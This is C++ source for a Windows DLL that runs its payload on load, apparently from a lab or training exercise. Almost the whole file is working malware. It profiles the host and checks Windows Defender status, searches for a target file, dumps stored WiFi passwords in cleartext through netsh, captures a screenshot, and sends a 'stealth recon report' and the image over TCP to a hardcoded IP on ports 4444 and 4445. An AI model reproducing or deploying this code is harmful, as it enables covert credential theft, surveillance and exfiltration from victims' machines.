#include <winsock2.h>
#include <windows.h>
#include <ws2tcpip.h>
#include <string>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <gdiplus.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "gdiplus.lib")

using namespace Gdiplus;
using namespace std;
namespace fs = std::filesystem;

class SystemProfiler {
public:
    string getProfile1() {
        string result = "";
        string archname;

        SYSTEM_INFO pi;
        GetSystemInfo(&pi);
        result += "CPU CORES: " + to_string(pi.dwNumberOfProcessors) + "\n";

        switch (pi.wProcessorArchitecture) {
            case PROCESSOR_ARCHITECTURE_AMD64: archname = "x64"; break;
            case PROCESSOR_ARCHITECTURE_INTEL: archname = "x86"; break;
            case PROCESSOR_ARCHITECTURE_ARM:   archname = "ARM"; break;
            case PROCESSOR_ARCHITECTURE_ARM64: archname = "ARM64"; break;
            default: archname = "unknown";
        }
        result += "CPU ARCHITECTURE: " + archname + "\n";

        MEMORYSTATUSEX mem;
        mem.dwLength = sizeof(mem);
        GlobalMemoryStatusEx(&mem);
        result += "RAM TOTAL: " + to_string(mem.ullTotalPhys / (1024 * 1024 * 1024)) + "GB\n";
        result += "RAM LOAD: " + to_string(mem.dwMemoryLoad) + "%\n";

        SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_ENUMERATE_SERVICE);
        if (!scm) {
            result += "SCM FAILED: " + to_string(GetLastError()) + "\n";
        } else {
            SC_HANDLE svc = OpenServiceA(scm, "WinDefend", SERVICE_QUERY_STATUS);
            if (!svc) {
                result += "OpenServiceA failed: " + to_string(GetLastError()) + "\n";
            } else {
                SERVICE_STATUS ss;
                if (QueryServiceStatus(svc, &ss)) {
                    if (ss.dwCurrentState == SERVICE_RUNNING)
                        result += "Windows Defender: Active \n";
                    else
                        result += "Windows Defender: INACTIVE \n";
                }
                CloseServiceHandle(svc);
            }
            CloseServiceHandle(scm);
        }

        return result;
    }
};


class FileHunter {
public:
    string hunt(const string& path) {
        try {
            fs::recursive_directory_iterator it(
                "C:\\Users\\Ace\\Documents\\vscode",
                fs::directory_options::skip_permission_denied
            );
            fs::recursive_directory_iterator end;
            while (it != end) {
                try {
                    if (it->is_regular_file() && it->path().filename() == path)
                        return "Target file Found: " + it->path().string() + "\n";
                    ++it;
                } catch (const fs::filesystem_error&) {
                    it.disable_recursion_pending();
                    ++it;
                }
            }
        } catch (const fs::filesystem_error& e) {
            return string("Filesystem error: ") + e.what() + "\n";
        }
        return "Target not found\n";
    }
};

class ScreenshotCapture {
public:
    string capture(const string& savePath) {
        GdiplusStartupInput gdiplusInput;
        ULONG_PTR gdiplusToken;

        Status startStatus = GdiplusStartup(&gdiplusToken, &gdiplusInput, NULL);
        if (startStatus != Ok) {
            return "Failed to initialize GDI+. Error Code: " + to_string(startStatus) + "\n";
        }

        int width  = GetSystemMetrics(SM_CXSCREEN);
        int height = GetSystemMetrics(SM_CYSCREEN);

        HDC hdcScreen = GetDC(NULL);
        if (!hdcScreen) {
            GdiplusShutdown(gdiplusToken);
            return "Failed to get screen DC\n";
        }

        HDC hdcMem = CreateCompatibleDC(hdcScreen);
        if (!hdcMem) {
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return "Failed to create compatible DC\n";
        }

        HBITMAP hbitmap = CreateCompatibleBitmap(hdcScreen, width, height);
        if (!hbitmap) {
            DeleteDC(hdcMem);
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return "Failed to create compatible bitmap\n";
        }

        HBITMAP hOld = (HBITMAP)SelectObject(hdcMem, hbitmap);

        if (!BitBlt(hdcMem, 0, 0, width, height, hdcScreen, 0, 0, SRCCOPY)) {
            SelectObject(hdcMem, hOld);
            DeleteObject(hbitmap);
            DeleteDC(hdcMem);
            ReleaseDC(NULL, hdcScreen);
            GdiplusShutdown(gdiplusToken);
            return "Failed to capture screen via BitBlt\n";
        }

        Status stat;
        {
            Bitmap bitmap(hbitmap, NULL);
            CLSID bmpClsid;
            CLSIDFromString(L"{557CF400-1A04-11D3-9A73-0000F81EF32E}", &bmpClsid);
            wstring wideSavePath(savePath.begin(), savePath.end());
            stat = bitmap.Save(wideSavePath.c_str(), &bmpClsid, NULL);
        }

        SelectObject(hdcMem, hOld);
        DeleteObject(hbitmap);
        DeleteDC(hdcMem);
        ReleaseDC(NULL, hdcScreen);
        GdiplusShutdown(gdiplusToken);

        if (stat == Ok) {
            return "Screenshot successfully saved to: " + savePath + "\n";
        } else {
            return "Failed to save screenshot. GDI+ Error Code: " + to_string(stat) + "\n";
        }
    }
};

class Wifi {
public:
    string profile() {
        string result = "WiFi Credentials:\n";
        FILE* pipe = _popen("netsh wlan show profiles", "r");
        if (!pipe) return "Failed to get WiFi profiles\n";

        string profiles[64];
        int count = 0;
        char buf[256];

        while (fgets(buf, sizeof(buf), pipe)) {
            string line(buf);
            if (line.find("All User Profile") != string::npos) {
                size_t pos = line.find(":");
                if (pos == string::npos) continue;
                string p = line.substr(pos + 2);
                p.erase(p.find_last_not_of(" \n\r") + 1);
                if (!p.empty() && count < 64) {
                    profiles[count++] = p;
                }
            }
        }
        _pclose(pipe);

        for (int i = 0; i < count; i++) {
            string cmd = "netsh wlan show profile name=\"" + profiles[i] + "\" key=clear";
            FILE* p2 = _popen(cmd.c_str(), "r");
            if (!p2) continue;

            bool found = false;
            char buf2[256];
            while (fgets(buf2, sizeof(buf2), p2)) {
                string line(buf2);
                if (line.find("Key Content") != string::npos) {
                    size_t pos = line.find(":");
                    if (pos == string::npos) continue;
                    string pass = line.substr(pos + 2);
                    pass.erase(pass.find_last_not_of(" \n\r") + 1);
                    result += "  " + profiles[i] + " : " + pass + "\n";
                    found = true;
                }
            }
            if (!found) {
                result += "  " + profiles[i] + " : [No password / Open network]\n";
            }
            _pclose(p2);
        }
        return result;
    }
};

class Exfile {
private:
    string ip;
    int port;
public:
    Exfile(const string& aIP, int aPort) {
        ip   = aIP;
        port = aPort;
    }
    bool sendFile(const string& filePath) {
        WSADATA wsa;
        int start = WSAStartup(MAKEWORD(2, 2), &wsa);
        if (start != 0) return false;
        SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
        if (sock == INVALID_SOCKET) {
            WSACleanup();
            return false;
        }
        sockaddr_in server;
        server.sin_family      = AF_INET;
        server.sin_port        = htons(port);
        server.sin_addr.s_addr = inet_addr(ip.c_str());
        if (connect(sock, (sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
            closesocket(sock);
            WSACleanup();
            return false;
        }
        ifstream file(filePath, ios::binary);
        if (!file.is_open()) {
            closesocket(sock);
            WSACleanup();
            return false;
        }
        char buf[4096];
        while (file.read(buf, sizeof(buf)) || file.gcount() > 0)
            send(sock, buf, (int)file.gcount(), 0);
        file.close();
        closesocket(sock);
        WSACleanup();
        return true;
    }
};

class ReconOrchestrator {
public:
    SystemProfiler    profiler;
    FileHunter        hunter;
    Wifi              w1;
    ScreenshotCapture screen;
    Exfile            r1;
    Exfile            r2;

    ReconOrchestrator() : r1("192.168.85.129", 4444), r2("192.168.85.129", 4445) {}

    void run() {
        cout << "Starting System Profiling...\n";
        string sysProfile = profiler.getProfile1();
        cout << "System Profile Collected:\n" << sysProfile << "\n";

        cout << "Starting File Hunt...\n";
        string fileResult = hunter.hunt("task4.cpp");
        cout << "File Hunt Result: " << fileResult << "\n";

        cout << "Starting Credential Dump...\n";
        string credResult = w1.profile();
        cout << "Credentials Collected\n";

        cout << "Writing Report...\n";
        ofstream report("C:\\hacking\\report.txt", ios::out);
        if (!report.is_open()) {
            cout << "FAILED to create report file! Check permissions.\n";
            return;
        }
        report << "=== STEALTH RECON REPORT ===\n\n";
        report << "System Profile\n" << sysProfile << "\n";
        report << "File Hunt\n"      << fileResult  << "\n";
        report << "Credentials\n"   << credResult  << "\n";
        report << "Screenshot\n"    << "C:\\Users\\Public\\recon_screenshot.bmp" << "\n";
        report.close();

        bool reportSent = r1.sendFile("C:\\hacking\\report.txt");
        if (reportSent) {
            cout << "Report sent successfully!\n";
        } else {
            cout << "Failed to send report (is the server running?)\n";
        }
       
        cout << "Taking Screenshot...\n";
        string screenResult = screen.capture("C:\\Users\\Public\\recon_screenshot.bmp");
        cout << "" << screenResult << "\n";
        Sleep(500);

        bool screenSent = r2.sendFile("C:\\Users\\Public\\recon_screenshot.bmp");
        if (screenSent) {
            cout << "Screenshot sent successfully!\n";
        } else {
            cout << "Failed to send screenshot (is the server running?)\n";
        }
    }
};
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
        HANDLE hThread = CreateThread(
            NULL, 0,
            [](LPVOID) -> DWORD {
                Sleep(1000);
                ReconOrchestrator recon;
                recon.run();
                return 0;
            },
            NULL, 0, NULL
        );
        if (hThread) CloseHandle(hThread);
    }
    return TRUE;
}
